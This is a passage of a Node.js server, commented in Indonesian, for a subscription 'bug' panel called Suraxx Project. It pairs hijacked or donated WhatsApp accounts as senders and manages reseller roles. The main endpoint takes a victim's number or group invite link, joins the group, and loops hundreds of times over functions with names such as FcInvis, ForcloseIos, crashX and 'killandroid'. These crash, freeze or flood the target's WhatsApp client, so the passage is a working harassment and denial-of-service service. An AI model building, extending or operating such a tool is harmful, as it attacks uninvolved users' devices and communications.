  const senderMode = req.query.senderMode || 'private';

  const groupRegex = /chat\.whatsapp\.com\/([A-Za-z0-9]+)/;
  const isGroupLink = groupRegex.test(target || '');
  const isGroupJid = typeof target === 'string' && target.endsWith('@g.us');

  if (!isGroupLink && !isGroupJid) {
    target = (target || "").replace(/\D/g, "");
  }

  console.log(`[📤] target=${target} | bug=${bug} | mode=${senderMode}`);

  const keyInfo = activeKeys[key] || loadKeyList().find(k=>k.key===key||k.sessionKey===key);
  if (!keyInfo) return res.json({ valid: false });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.json({ valid: false });

  const roleCooldowns = { "member":250, "reseller":290, "admin":60, "high admin":30, "vip":10, "owner":1, "high owner":1 };
  const role = user.role || "member";
  const cooldownSeconds = roleCooldowns[role] ?? 60;

  if (!user.lastSend) user.lastSend = 0;
  const now = Date.now();
  const diffSeconds = Math.floor((now - user.lastSend) / 1000);

  if (diffSeconds < cooldownSeconds) {
    return res.json({
      valid: true, sended: false,
      cooldown: true, wait: cooldownSeconds - diffSeconds,
    });
  }

  user.lastSend = now;
  saveDatabase(db);

  res.json({ valid: true, sended: true, cooldown: false, role });

  setImmediate(async () => {
    saveUserLog(user.username, "bug",
      `Kirim Bug: ${bug.toUpperCase()}`,
      `Target: ${target} | Mode: ${senderMode} | Role: ${role}`
    );

    let sock = null;

    // ── Cek akses sender global ──────────────────────────────────────
    const allowedGlobalRoles = ['high owner', 'owner', 'high admin', 'admin', 'reseller', 'vip', 'member',];
    const isAllowedGlobal = allowedGlobalRoles.includes(user.role);

    if (senderMode === 'global' && isAllowedGlobal) {
      // Pool global = HANYA sender dari global_pool (dari member)
      const globalEntries = Object.entries(activeConnections).filter(
        ([name]) => connectionMeta[name] && connectionMeta[name].type === 'global'
      );
      if (globalEntries.length === 0) {
        console.warn(`[❌] Global: tidak ada global sender aktif (global_pool kosong).`);
        return;
      }
      sock = globalEntries[Math.floor(Math.random() * globalEntries.length)][1];
      console.log(`[🌍] Global sender dipilih. Role: ${user.role} | Total global pool: ${globalEntries.length}`);

    } else if (senderMode === 'global' && !isAllowedGlobal) {
      // Role member tidak boleh global → fallback ke private
      console.warn(`[⛔] Role '${user.role}' tidak diizinkan akses global. Fallback ke private.`);
      sock = await checkActiveSessionInFolder(user.username);
      if (!sock) {
        console.warn(`[❌] Private fallback: tidak ada sock untuk ${user.username}.`); return;
      }

    } else if (user.role === 'vip') {
      let pool = [];
      const vipPath = path.join(__dirname, 'vip');
      const userPath = path.join(__dirname, 'permenmd', user.username);
      if (fs.existsSync(vipPath)) pool.push(...getActiveSocketsFromPath(vipPath));
      if (fs.existsSync(userPath)) pool.push(...getActiveSocketsFromPath(userPath));
      if (pool.length === 0) {
        console.warn(`[❌] VIP: tidak ada sock.`); return;
      }
      sock = pool[Math.floor(Math.random() * pool.length)];
      console.log(`[👑] VIP pool. Total: ${pool.length}`);

    } else {
      sock = await checkActiveSessionInFolder(user.username);
      if (!sock) {
        console.warn(`[❌] Private: tidak ada sock untuk ${user.username}.`); return;
      }
      console.log(`[🔒] Private: ${user.username}`);
    }

    const attemptSend = async (sock, retry = false) => {
      let sessionName = null;
      try {
        for (const [k, v] of Object.entries(activeConnections)) {
          if (v === sock) { sessionName = k; break; }
        }

        let targetJid = "";

        if (isGroupLink) {
          const inviteCode = target.match(groupRegex)[1];
          console.log(`[🔗] Invite: ${inviteCode}`);
          let groupInfo;
          try { groupInfo = await sock.groupGetInviteInfo(inviteCode); }
          catch (e) { throw new Error("Invite group invalid / expired"); }
          targetJid = groupInfo.id;
          try {
            await sock.groupAcceptInvite(inviteCode);
            console.log(`[✅] Join group: ${targetJid}`);
          } catch { console.log(`[⚠️] Already joined`); }

        } else if (isGroupJid) {
          targetJid = target;
        } else {
          targetJid = target.replace(/\D/g, "") + "@s.whatsapp.net";
        }

        console.log(`[🎯] JID: ${targetJid}`);

        switch (bug) {
          case "fceh":
            for (let i = 0; i < 300; i++) {
             //await EfcehBangReymon(sock, targetJid);
             //await sleep(1500);
             await FcInvis(sock, targetJid);
             await sleep(1500);
            }
            break;
          case "fcehjir":
            for (let i = 0; i < 500; i++) {
             await ReymonGantengEfcihV2p(sock, targetJid);
             await sleep(1500);
            }
            break;
          case "lockchet":
            for (let i = 0; i < 300; i++) {
             await blankStck(sock, targetJid);
             await sleep(1000); 
            }
            break;
          case "lockgbjir":
            for (let i = 0; i < 25; i++) {
             await bandGB(sock, targetJid);
            }
            break;
          case "delaydrain":
            for (let i = 0; i < 500; i++) {
             await BebasSpam(sock, targetJid);
             await maling(sock, targetJid);
             await ngaceng(sock, targetJid);
             await sleep(2000); 
            }
            break;
          case "crashhard":
            for (let i = 0; i < 200; i++) {
             await emaklom(sock, targetJid);
             await sleep(1500); 
            }
            break;
          case "delayhard":
            for (let i = 0; i < 500; i++) {
             await XGrennn(sock, targetJid);
             await sleep(1500); 
            }
            break;
          case "killandroid":
            for (let i = 0; i < 100; i++) {
             await XGrenHarimauV2(sock, targetJid);
             await sleep(1500);
            }
            break;
          case "crashjir":
            for (let i = 0; i < 15; i++) {
             await DelaySpammaklowh(sock,targetJid);
             await sleep(1500);
            }
            break;
          case "crashui":
            for (let i = 0; i < 100; i++) {
             await zxxyXcrash(sock, targetJid);
             await sleep(1500);
            }
            break;
          case "fcih":
            for (let i = 0; i < 5; i++) {
             await CrashKlikMaklo(sock, targetJid); 
             await sleep(1500);
            }
            break;
          case "frezer":
            for (let i = 0; i < 300; i++) {
             await LockChatBeta(sock, targetJid);
             await sleep(1500);
            }
            break;
          case "fcios":
            for (let i = 0; i < 60; i++) {
             await ForcloseIos(sock, targetJid);
             await sleep(1000);
            }
            break;
          case "fcehih":
            for (let i = 0; i < 50; i++) {
             await ForcloseIos(sock, targetJid);
             await sleep(1000);
            }
            break;
          case "android_group":
            for (let i = 0; i < 100; i++) {
             await crashX(sock, targetJid);         
             await sleep(1000); 
            }
            break;
          case "lock_group":
            for (let i = 0; i < 25; i++) {
             await bandGB2(sock, targetJid);
            }
            break;
          case "roid_group":
            for (let i = 0; i < 200; i++) {
              await Ganggu(sock, targetJid);
              await sleep(2000);
            }
            break;
          case "freeje":
            for (let i = 0; i < 25; i++) {
            await BlankFreezeChatGroup(sock, targetJid);
            await sleep(1000);
            }
            break;
          case "freejegb":
            for (let i = 0; i < 25; i++) {
            await FrezeeXDelayGorup(sock, targetJid);
            await sleep(1000);
            }
            break;
          default:
            console.warn(`[⚠️] Bug '${bug}' tidak dikenal`);
        }

        console.log(`[✅] '${bug}' terkirim ke ${targetJid}`);
        return true;

      } catch (err) {
        console.warn(`[⚠️] ${err.message}`);
        if (sessionName && err.message === 'Connection Closed') {
          delete activeConnections[sessionName];
          console.log(`[🗑️] Session ${sessionName} dihapus`);
        }
        if (!retry) {
          const globalRolesRetry = ['high owner', 'owner', 'high admin', 'admin', 'reseller'];
          if (globalRolesRetry.includes(user.role) && senderMode === 'global') {
            // Retry: hanya dari global_pool
            const globalEntries = Object.entries(activeConnections).filter(
              ([n]) => connectionMeta[n] && connectionMeta[n].type === 'global'
            );
            if (globalEntries.length > 0) {
              const retrySock = globalEntries[Math.floor(Math.random() * globalEntries.length)][1];
              console.log(`[🔄] Global retry: ${globalEntries.length} global sender tersedia`);
              return await attemptSend(retrySock, true);
            }
          } else if (user.role === 'vip') {
            let pool = [];
            const vipPath = path.join(__dirname, 'vip');
            const userPath = path.join(__dirname, 'permenmd', user.username);
            if (fs.existsSync(vipPath)) pool.push(...getActiveSocketsFromPath(vipPath));
            if (fs.existsSync(userPath)) pool.push(...getActiveSocketsFromPath(userPath));
            if (pool.length > 0) {
              return await attemptSend(pool[Math.floor(Math.random() * pool.length)], true);
            }
          } else {
            const retrySock = await checkActiveSessionInFolder(user.username);
            if (retrySock) return await attemptSend(retrySock, true);
          }
        }
        console.warn(`[❌] Gagal kirim '${bug}' ke ${target}`);
        return false;
      }
    };

    await attemptSend(sock);
  });
});

function getActiveCredsInFolder(subfolderName) {
  const folderPath = path.join('permenmd', subfolderName);

  if (!fs.existsSync(folderPath)) return [];

  const jsonFiles = fs.readdirSync(folderPath).filter(f => f.endsWith(".json"));
  const activeCreds = [];

  for (const file of jsonFiles) {
    const sessionName = `${path.basename(file, ".json")}`;
    if (activeConnections[sessionName]) {
      activeCreds.push({
        sessionName: sessionName
      });
    }
  }

  return activeCreds;
}

app.get("/getActiveSenders", (req, res) => {
  const { key } = req.query;

  const keyInfo = activeKeys[key] || loadKeyList().find(k=>k.key===key||k.sessionKey===key);
  if (!keyInfo) return res.json({ valid: false, senders: [] });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.json({ valid: false, senders: [] });

  // Hanya 6 role ini yang boleh lihat active senders
  const allowedRoles = ['high owner', 'owner', 'high admin', 'admin', 'reseller', 'vip'];
  if (!allowedRoles.includes(user.role)) {
    console.warn(`[⛔] Role '${user.role}' tidak diizinkan akses /getActiveSenders`);
    return res.json({ valid: false, message: 'Akses ditolak. Role tidak diizinkan.', senders: [] });
  }

  // Hanya tampilkan sender GLOBAL (dari global_pool / member)
  const globalSenders = Object.keys(activeConnections).filter(
    name => connectionMeta[name] && connectionMeta[name].type === 'global'
  );
  console.log(`[✅] ${user.username} (${user.role}) getActiveSenders: ${globalSenders.length} global sender`);
  res.json({ valid: true, role: user.role, senders: globalSenders });
});

app.get("/getSenderStats", (req, res) => {
  const { key } = req.query;
  const keyInfo = activeKeys[key] || loadKeyList().find(k=>k.key===key||k.sessionKey===key);
  if (!keyInfo) return res.status(401).json({ error: "Invalid session key" });

  const username = keyInfo.username;
  const baseDir = 'permenmd';
  let privateCount = 0;
  let globalCount = 0;

  try {
    // 1. Hitung Global Pool
    const globalPoolPath = path.join(__dirname, baseDir, 'global_pool');
    if (fs.existsSync(globalPoolPath)) {
      const files = fs.readdirSync(globalPoolPath).filter(f => f.endsWith(".json"));
      files.forEach(f => {
        const sessionName = path.basename(f, ".json");
        if (activeConnections[sessionName]) globalCount++;
      });
    }

    // 2. Hitung Private milik user ini
    const userPath = path.join(__dirname, baseDir, username);
    if (fs.existsSync(userPath)) {
      const files = fs.readdirSync(userPath).filter(f => f.endsWith(".json"));
      files.forEach(f => {
        const sessionName = path.basename(f, ".json");
        if (activeConnections[sessionName]) privateCount++;
      });
    }

    res.json({
      valid: true,
      private: privateCount,
      global: globalCount
    });
  } catch (err) {
    console.error("[STATS ERROR]", err.message);
    res.status(500).json({ valid: false, error: "Server Error" });
  }
});

app.get("/mySender", (req, res) => {
  const { key } = req.query;
  const keyInfo = activeKeys[key] || loadKeyList().find(k=>k.key===key||k.sessionKey===key);
  if (!keyInfo) return res.status(401).json({ error: "Invalid session key" });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.status(401).json({ error: "User not found" });

  let conns = [];
  const globalRoles  = ['high owner', 'owner', 'high admin', 'admin', 'reseller', 'member',];
  const isGlobalRole = globalRoles.includes(user.role);
  const isVip        = user.role === 'vip';

  if (isGlobalRole) {
    // ── High Owner / Owner / High Admin / Admin / Reseller ─────────────────
    // Tampilkan: sender GLOBAL (dari global_pool) + sender PRIBADI sendiri
    console.log(`[${user.username}] Request mySender (Mode: ${user.role})`);

    // 1. Global sender — hanya yang type:'global' di connectionMeta
    const globalSenders = Object.keys(activeConnections).filter(
      name => connectionMeta[name] && connectionMeta[name].type === 'global'
    );
    globalSenders.forEach(name => {
      conns.push({ sessionName: name, source: 'global' });
    });

    // 2. Sender pribadi milik user ini saja
    const userPath = path.join(__dirname, 'permenmd', user.username);
    if (fs.existsSync(userPath)) {
      const userFiles = fs.readdirSync(userPath).filter(f => f.endsWith('.json'));
      userFiles.forEach(f => {
        const name = path.basename(f, '.json');
        if (activeConnections[name] && !conns.find(c => c.sessionName === name)) {
          conns.push({ sessionName: name, source: 'private' });
        }
      });
    }
    console.log(`[✅] ${user.username} (${user.role}): ${conns.filter(c=>c.source==='global').length} global + ${conns.filter(c=>c.source==='private').length} private`);

  } else if (isVip) {
    // ── VIP: VIP Pool + Sender Pribadi ─────────────────────────────────────
    console.log(`[${user.username}] Request mySender (VIP Mode: VIP Pool + Personal)`);

    const vipPath = path.join(__dirname, 'vip');
    if (fs.existsSync(vipPath)) {
      const vipFiles = fs.readdirSync(vipPath).filter(f => f.endsWith('.json'));
      vipFiles.forEach(f => {
        const name = path.basename(f, '.json');
        if (activeConnections[name]) {
          conns.push({ sessionName: name, source: 'vip' });
        }
      });
    }

    const userPath = path.join(__dirname, 'permenmd', user.username);
    if (fs.existsSync(userPath)) {
      const userFiles = fs.readdirSync(userPath).filter(f => f.endsWith('.json'));
      userFiles.forEach(f => {
        const name = path.basename(f, '.json');
        if (activeConnections[name] && !conns.find(c => c.sessionName === name)) {
          conns.push({ sessionName: name, source: 'personal' });
        }
      });
    }
    console.log(`[✅] VIP senders untuk ${user.username}: ${conns.length}`);

  } else {
    // ── Member: hanya sender pribadi ───────────────────────────────────────
    console.log(`[${user.username}] Request mySender (Private Mode)`);
    conns = getActiveCredsInFolder(user.username);
  }

  return res.json({
    valid: true,
    role: user.role,
    totalSenders: conns.length,
    connections: conns
  });
});

const connectVipSessions = async () => {
  const vipPath = path.join(__dirname, 'vip');
  if (!fs.existsSync(vipPath)) {
    console.log(`[👑] Folder vip/ tidak ditemukan, skip.`);
    return;
  }

  const sessions = fs.readdirSync(vipPath).filter(name =>
    fs.statSync(path.join(vipPath, name)).isDirectory()
  );

  console.log(`[👑] VIP sessions ditemukan: ${sessions.length}`);

  await Promise.all(
    sessions.map(sessionName => {
      if (activeConnections[sessionName]) {
        console.log(`[⏭️] VIP ${sessionName} sudah aktif, skip`);
        return Promise.resolve();
      }
      return connectSession(vipPath, sessionName);
    })
  );

  console.log(`[👑] Semua VIP session selesai diproses.`);
};

app.get("/getPairing", async (req, res) => {
  const { key, number, type } = req.query; // <-- Tangkap parameter type dari Dart
  const keyInfo = activeKeys[key] || loadKeyList().find(k=>k.key===key||k.sessionKey===key);
  if (!keyInfo) return res.json({ valid: false });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.status(401).json({ error: "Invalid session key" });
  if (!number) return res.status(400).json({ error: "Number is required" });

  try {
    const GLOBAL_POOL_DIR = 'global_pool';
    
    // LOGIKA BARU: Nentuin folder berdasarkan tombol yang dipencet (type)
    let targetOwner;
    let isGlobal = false;

    if (type === 'global') {
      targetOwner = GLOBAL_POOL_DIR;
      isGlobal = true;
      console.log(`[🌍 PAIRING] Request Global → simpan ke global_pool: ${number}`);
    } else {
      targetOwner = user.username;
      isGlobal = false;
      console.log(`[🔒 PAIRING] Request Private → simpan ke pribadi (${user.username}): ${number}`);
    }
    
    const baseDir = path.join("permenmd", targetOwner);
    const sessionDir = path.join(baseDir, number);

    if (fs.existsSync(sessionDir)) {
      fs.rmSync(sessionDir, { recursive: true, force: true });
    }

    if (!fs.existsSync(baseDir)) {
      fs.mkdirSync(baseDir, { recursive: true });
    }

    fs.mkdirSync(sessionDir, { recursive: true });

    const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
    const { version } = await fetchLatestBaileysVersion();

    const sock = makeWASocket({
      keepAliveIntervalMs: 50000,
      logger: pino({ level: "silent" }),
      auth: state,
      syncFullHistory: true,
      markOnlineOnConnect: true,
      connectTimeoutMs: 60000,
      defaultQueryTimeoutMs: 0,
      generateHighQualityLinkPreview: true,
      browser: ["Ubuntu", "Chrome", "20.0.04"],
      version
    });

    sock.ev.on("creds.update", saveCreds);

    sock.ev.on("connection.update", async ({ connection, lastDisconnect }) => {
      if (connection === "close") {
        const isLoggedOut = lastDisconnect?.error?.output?.statusCode === DisconnectReason.loggedOut;
        if (!isLoggedOut) {
          await waiting(3000);
          await pairingWa(number, targetOwner); // Reconnect ke folder yang sesuai
        } else {
          delete activeConnections[number];
        }
      }
    });

    if (!sock.authState.creds.registered) {
      await waiting(1200);
      const code = await sock.requestPairingCode(number, "SURAXXXX");
      if (code) {
        return res.json({ 
          valid: true, 
          number, 
          pairingCode: code,
          senderType: isGlobal ? 'global' : 'private' // Kirim balik tipenya ke Dart
        });
      }
      return res.json({ valid: false });
    }

    return res.json({ valid: false });
  } catch (err) {
    return res.status(500).json({ error: err.message });
  }
});

app.get("/createAccount", async (req, res) => {
  const { key, newUser, pass, day, role: requestedRole } = req.query;
  console.log(`[👤 CREATE] Request create user '${newUser}' role '${requestedRole}' dengan key '${key}'`);

  const keyInfo = activeKeys[key] || loadKeyList().find(k=>k.key===key||k.sessionKey===key);
  if (!keyInfo) {
    console.log("[❌ CREATE] Key tidak valid.");
    return res.json({ valid: false, error: true, message: "Invalid key." });
  }

  const db = loadDatabase();
  const creator = db.find(u => u.username === keyInfo.username); 

  if (!creator) {
    console.log(`[❌ CREATE] ${creator?.username || "Unknown"} tidak memiliki izin.`);
    return res.json({valid:true,authorized:false,created:false,message:"Unauthorized creator role"});
  }

  const roleLimits = {
    "high owner": 999,
    owner: 50,
    "high admin": 45,
    admin: 35,
    reseller: 30
  };

  const currentLimit = roleLimits[creator.role] || 0;
  const currentMonth = new Date().toISOString().slice(0, 7);

  if (!creator.usageLog || creator.usageLog.month !== currentMonth) {
    creator.usageLog = { count: 0, month: currentMonth };
  }

  if (creator.usageLog.count >= currentLimit) {
    console.log(`[❌ CREATE] Limit akun bulan ${creator.role} (${currentLimit}) telah tercapai.`);
    return res.json({
      valid: true,
      created: false,
      limitReached: true,
      message: `Limit pembuatan akun bulan ini (${currentLimit}) telah tercapai.`
    });
  }

  // Hierarki role yang boleh dibuat oleh masing-masing creator
  const createHierarchy = {
    "high owner": ['high owner', 'owner', 'high admin', 'admin', 'reseller', 'vip', 'member'],
    owner:      ['owner', 'high admin', 'admin', 'reseller', 'vip', 'member'],
    "high admin": ['high admin', 'admin', 'reseller', 'vip', 'member'],
    admin:      ['admin', 'reseller', 'vip', 'member'],
    reseller:   ['member']
  };

  const targetRole = requestedRole || 'member';
  const allowedRoles = createHierarchy[creator.role] || [];

  if (!allowedRoles.includes(targetRole)) {
    console.log(`[❌ CREATE] ${creator.role} tidak boleh membuat role ${targetRole}.`);
    return res.json({ valid: true, authorized: false, created: false, message: `Role ${creator.role} tidak bisa membuat akun dengan role ${targetRole}.` });
  }

  if (creator.role === "reseller" && parseInt(day) > 30) {
    console.log("[❌ CREATE] Reseller tidak boleh membuat akun lebih dari 30 hari.");
    return res.json({ valid: true, created: false, invalidDay: true, message: "Reseller can only create accounts up to 30 days." });
  }

  if (db.find(u => u.username === newUser)) {
    console.log("[❌ CREATE] Username sudah digunakan.");
    return res.json({ valid: true, created: false, message: "Username already exists." });
  }

  const expired = new Date();
  expired.setDate(expired.getDate() + parseInt(day));

  const newAccount = {
    username: newUser,
    password: pass,
    expiredDate: expired.toISOString().split("T")[0],
    role: targetRole,
    parent: creator.username,
  };

  db.push(newAccount);
  creator.usageLog.count++;
  saveDatabase(db);

  saveUserLog(
    creator.username,
    "create",
    "Buat Akun Member",
    `User: ${newUser} | Durasi: ${day} Hari`
  );

  console.log(`[✅ CREATE] Akun berhasil dibuat: ${newAccount} (Sisa Kuota: ${currentLimit - creator.usageLog.count})`);
  const logLine = `${creator.username} Created ${newUser} duration ${day}\n`;
  appendLogAsync('logUser.txt', logLine);

  // Kirim notifikasi Telegram — MARKDOWN
  const waktuCreate = new Date().toLocaleString('id-ID', { timeZone: 'Asia/Jakarta' });
  const sisaKuota = currentLimit - creator.usageLog.count;
  const notifText =
    `🔔 *NOTIFIKASI CREATE AKUN*\n\n` +
    `👤 *Creator:* ${creator.username}\n` +
    `✅ *User Baru:* ${newUser}\n` +
    `🎯 *Role:* ${targetRole || 'member'}\n` +
    `📅 *Durasi:* ${day} hari\n` +
    `⏳ *Expired:* ${newAccount.expiredDate}\n` +
    `📊 *Sisa Slot:* ${sisaKuota}\n\n` +
    `🕐 *Waktu:* ${waktuCreate}\n` +
    `━━━━━━━━━━━━━━━━━━━\n` +
    `🔹 *Suraxx Project*`;

  try {
    await sendTelegramNotif(notifText);
    console.log('[NOTIF CREATE ✅] Notif create terkirim');
  } catch (tgErr) {
    console.error('[NOTIF CREATE ❌] Gagal kirim notif:', tgErr.message);
  }

  return res.json({ valid: true, created: true, user: newAccount });
});

app.get("/deleteUser", async (req, res) => {
  const { key, username } = req.query;
  console.log(`[🗑️ DELETE] Request hapus user '${username}' oleh key '${key}'`);

  const keyInfo = activeKeys[key] || loadKeyList().find(k=>k.key===key||k.sessionKey===key);
  if (!keyInfo) {
    console.log("[❌ DELETE] Key tidak valid.");
    return res.json({ valid: false, error: true, message: "Invalid key." });
  }

  const db = loadDatabase();
  const deleter = db.find(u => u.username === keyInfo.username);
  const targetUser = db.find(u => u.username === username);

  if (!deleter || !targetUser) {
    return res.json({ valid: true, deleted: false, message: "User not found." });
  }

  // Hanya high owner/owner yang bisa menghapus role owner/high owner
  if (['high owner', 'owner'].includes(targetUser.role) && !['high owner', 'owner'].includes(deleter.role)) {
    console.log(`[❌ DELETE] ${deleter.role} tidak boleh menghapus role owner/high owner.`);
    return res.json({ 
      valid: true, 
      authorized: false, 
      message: "Only owner/high owner can delete another owner account." 
    });
  }

  const roleLevel = {
    "high owner": 7,
    owner: 6,
    "high admin": 5,
    admin: 4,
    reseller: 3,
    vip: 2,
    member: 1
  };

  const deleterLevel = roleLevel[deleter.role] || 0;
  const targetLevel = roleLevel[targetUser.role] || 0;

  // Owner bisa hapus owner lain (level sama)
  if (deleterLevel < targetLevel) {
    console.log(`[❌ DELETE] ${deleter.role} (Lv ${deleterLevel}) tidak boleh menghapus ${targetUser.role} (Lv ${targetLevel}).`);
    return res.json({ valid: true, authorized: false, message: "You cannot delete a user with higher rank." });
  }

  const index = db.findIndex(u => u.username === username);
  if (index !== -1) {
    const deletedUser = db[index];
    db.splice(index, 1);
    saveDatabase(db);

    const logLine = `${deleter.username} Deleted ${username}\n`;
    appendLogAsync('logUser.txt', logLine);
    
    // Kirim notifikasi Telegram — MARKDOWN
    const waktuDelete = new Date().toLocaleString('id-ID', { timeZone: 'Asia/Jakarta' });
    const deletedRole = deletedUser.role || '-';
    const notifTextDel =
      `🔔 *NOTIFIKASI HAPUS AKUN*\n\n` +
      `👤 *Dihapus oleh:* ${deleter.username}\n` +
      `📛 *Username:* ${deletedUser.username}\n` +
      `🎯 *Role:* ${deletedRole}\n\n` +
      `🕐 *Waktu:* ${waktuDelete}\n` +
      `━━━━━━━━━━━━━━━━━━━\n` +
      `🔹 *Suraxx Project*`;

    try {
      await sendTelegramNotif(notifTextDel);
      console.log('[NOTIF DELETE ✅] Notif delete terkirim');
    } catch (tgErr) {
      console.error('[NOTIF DELETE ❌] Gagal kirim notif:', tgErr.message);
    }
    
    console.log("[✅ DELETE] User berhasil dihapus:", deletedUser);
    return res.json({ valid: true, deleted: true, user: deletedUser });
  }

  return res.json({ valid: true, deleted: false, message: "Failed to delete user." });
});

app.get('/ping', (req, res) => {
  res.send('pong');
});

app.get("/listUsers", (req, res) => {
  const { key } = req.query;
  console.log(`[📋 LIST] Request lihat semua user oleh key '${key}'`);

  const keyInfo = activeKeys[key] || loadKeyList().find(k=>k.key===key||k.sessionKey===key);
  if (!keyInfo) {
    console.log("[❌ LIST] Key tidak valid.");
    return res.json({ valid: false, error: true, message: "Invalid key." });
  }

  const db = loadDatabase();
  const requester = db.find(u => u.username === keyInfo.username);

  if (!requester || !["high owner", "owner", "high admin", "admin"].includes(requester.role)) {
    console.log(`[❌ LIST] ${requester?.username || "Unknown"} tidak memiliki izin melihat list.`);
    
  }

  const users = db.map(u => ({
    username: u.username,
    expiredDate: u.expiredDate,
    role: u.role || "member",
    parent: u.parent || "SYSTEM"
  }));

  return res.json({ valid: true, authorized: true, users });
});

app.get("/userAdd", async (req, res) => {
  const { key, username, password, role, day } = req.query;
  console.log(`[➕ USERADD] ${username} dengan role ${role} oleh key ${key}`);

  const keyInfo = activeKeys[key] || loadKeyList().find(k=>k.key===key||k.sessionKey===key);
  if (!keyInfo) return res.json({ valid: false, message: "Invalid key." });

  const db = loadDatabase();
  const creator = db.find(u => u.username === keyInfo.username); 

  // HIERARKI ROLE BARU
  const hierarchy = {
    "high owner": ['high owner', 'owner', 'high admin', 'admin', 'reseller', 'vip', 'member'],
    owner: ['owner', 'high admin', 'admin', 'reseller', 'vip', 'member'],
    "high admin": ['high admin', 'admin', 'reseller', 'vip', 'member'],
    admin: ['admin','reseller', 'vip', 'member'],
    reseller: ['member']
  };

  const creatorRole = (creator.role || "member");
  const targetRole = (role || "member");

  if (!creator) {
    console.log("[❌ USERADD] Tidak diizinkan (Role salah/Unauthorized).");
    return res.json({valid:true,authorized:false,created:false,message:"Unauthorized creator role"});
  }

  // ✅ Tidak ada pengecekan khusus untuk owner - Owner bebas buat owner lain

  if (!hierarchy[creatorRole].includes(targetRole)) {
    console.log(`[❌ USERADD] ${creatorRole} tidak boleh membuat ${targetRole}.`);
    return res.json({ valid: true, authorized: false, message: `Role ${creatorRole} cannot create ${targetRole}.` });
  }

  const roleLimits = {
    "high owner": 999,
    owner: 50,
    "high admin": 45,
    admin: 35,
    reseller: 30
  };

  const currentLimit = roleLimits[creatorRole] || 0;
  const currentMonth = new Date().toISOString().slice(0, 7);

  if (!creator.usageLog || creator.usageLog.month !== currentMonth) {
    creator.usageLog = { count: 0, month: currentMonth };
  }

  if (creator.usageLog.count >= currentLimit) {
    console.log(`[❌ USERADD] Limit akun bulan ${creatorRole} (${currentLimit}) telah tercapai.`);
    return res.json({
      valid: true,
      created: false,
      limitReached: true,
      message: `Limit pembuatan akun bulan ini (${currentLimit}) telah tercapai.`
    });
  }

  if (db.find(u => u.username === username)) {
    console.log("[❌ USERADD] Username sudah ada.");
    return res.json({ valid: true, created: false, message: "Username already exists." });
  }

  const expired = new Date();
  expired.setDate(expired.getDate() + parseInt(day));

  const newUser = {
    username,
    password,
    role: targetRole,
    expiredDate: expired.toISOString().split("T")[0],
  };

  db.push(newUser);
  creator.usageLog.count++;
  saveDatabase(db);

  const logLine = `${creator.username} Created ${username} Role ${role} Days ${day}\n`;
  appendLogAsync('logUser.txt', logLine);
  const sisaKuotaUA = currentLimit - creator.usageLog.count;
  console.log(`[✅ USERADD] User berhasil dibuat: ${newUser} (Sisa Kuota: ${sisaKuotaUA})`);

  // === KIRIM NOTIF TELEGRAM ===
  const waktuUA = new Date().toLocaleString('id-ID', { timeZone: 'Asia/Jakarta' });
  const notifUA =
    `🔔 *NOTIFIKASI CREATE AKUN*\n\n` +
    `👤 *Creator:* ${creator.username}\n` +
    `✅ *User Baru:* ${username}\n` +
    `🎯 *Role:* ${targetRole || 'member'}\n` +
    `📅 *Durasi:* ${day} hari\n` +
    `⏳ *Expired:* ${expired.toISOString().split("T")[0]}\n` +
    `📊 *Sisa Slot:* ${sisaKuotaUA}\n\n` +
    `🕐 *Waktu:* ${waktuUA}\n` +
    `━━━━━━━━━━━━━━━━━━━\n` +
    `🔹 *Suraxx Project*`;

  try {
    await sendTelegramNotif(notifUA);
    console.log('[NOTIF USERADD ✅] Notif terkirim');
  } catch (e) {
    console.error('[NOTIF USERADD ❌]', e.message);
  }
  // ============================

  return res.json({ valid: true, authorized: true, created: true, user: newUser });
});

app.get("/editUser", (req, res) => {
  const { key, username, addDays } = req.query;
  console.log(`[🛠️ EDIT] Tambah masa aktif ${username} +${addDays} hari oleh key ${key}`);

  const keyInfo = activeKeys[key] || loadKeyList().find(k=>k.key===key||k.sessionKey===key);
  if (!keyInfo) return res.json({ valid: false, message: "Invalid key." });

  const db = loadDatabase();
  const editor = db.find(u => u.username === keyInfo.username);
  const targetUser = db.find(u => u.username === username);

  if (!editor || !["high owner", "owner", "high admin", "admin", "reseller"].includes(editor.role)) {
    console.log("[❌ EDIT] Tidak diizinkan.");
    
  }

  if (!targetUser) {
    console.log("[❌ EDIT] User tidak ditemukan.");
    return res.json({ valid: true, edited: false, message: "User not found." });
  }

  // Owner bisa edit owner lain, hapus blok pengecekan khusus

  const roleLevel = {
    "high owner": 7, owner: 6, "high admin": 5, admin: 4, reseller: 3, vip: 2, member: 1
  };
  
  // Owner bisa edit owner lain (level sama)
  if (roleLevel[editor.role] < roleLevel[targetUser.role]) {
     return res.json({ valid: true, edited: false, message: "Cannot edit user with higher rank." });
  }

  if (editor.role === "reseller" && parseInt(addDays) > 30) {
    console.log("[❌ EDIT] Reseller tidak boleh menambah masa aktif lebih dari 30 hari.");
    return res.json({ valid: true, edited: false, invalidDay: true, message: "Reseller can only add up to 30 days." });
  }

  const currentDate = new Date(targetUser.expiredDate);
  currentDate.setDate(currentDate.getDate() + parseInt(addDays));
  targetUser.expiredDate = currentDate.toISOString().split("T")[0];

  saveDatabase(db);
  const logLine = `${editor.username} Edited ${targetUser.username} Add Days ${addDays}\n`;
  appendLogAsync('logUser.txt', logLine);
  console.log("[✅ EDIT] Masa aktif diperbarui:", targetUser);
  return res.json({ valid: true, authorized: true, edited: true, user: targetUser });
});


app.get("/getStats", (req, res) => {

  const db = loadDatabase();
  const totalUsers = db.length;

  // FIX: Online user = yang benar-benar terkoneksi WS saat ini
  const onlineUsers = Object.keys(wsClients).length;

  // Hitung per role
  const roleCount = {};
  db.forEach(u => {
    const r = u.role || "member";
    roleCount[r] = (roleCount[r] || 0) + 1;
  });

  return res.json({
    valid: true,
    totalUsers,
    onlineUsers,
    roleCount
  });
});

// Alias /stats → sama dengan /getStats
app.get("/stats", (req, res) => { req.url = "/getStats?" + (req.url.split("?")[1]||""); app.handle(req, res); });

app.get("/getLog", (req, res) => {
  const { key } = req.query;

  const keyInfo = activeKeys[key] || loadKeyList().find(k=>k.key===key||k.sessionKey===key);
